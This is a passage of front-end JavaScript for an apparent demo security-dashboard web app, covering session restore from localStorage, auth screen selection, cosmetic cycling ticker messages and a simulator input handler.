  const storedUser = loadStoredUser();
  const activeSession = localStorage.getItem('demoWebSession') === '1';
  if (storedUser && activeSession) {
    sessionUser = storedUser;
    showDashboard();
  } else if (storedUser) {
    showAuth('signin');
  } else {
    showAuth('signup');
  }

  // Ticker messages cycle
  const tickerMessages = [
    'SYSTEM ONLINE — MONITORING ALL CHANNELS',
    'THREAT INTELLIGENCE FEEDS ACTIVE',
    'REAL-TIME PACKET INSPECTION ENABLED',
    'BEHAVIORAL ANALYSIS ENGINE RUNNING',
    'ALL DETECTION MODULES OPERATIONAL',
    'NETWORK ANOMALY DETECTION: ACTIVE',
  ];
  let tickerIdx = 0;
  setInterval(() => {
    tickerIdx = (tickerIdx + 1) % tickerMessages.length;
    const el = document.getElementById('ticker');
    if (el) el.textContent = tickerMessages[tickerIdx];
  }, 8000);

  // Allow Enter key in simulator
  document.getElementById('sim-input').addEventListener('keydown', e => {
    if (e.key === 'Enter') sendManual();
  });

  syncStateFromBackend();
})();
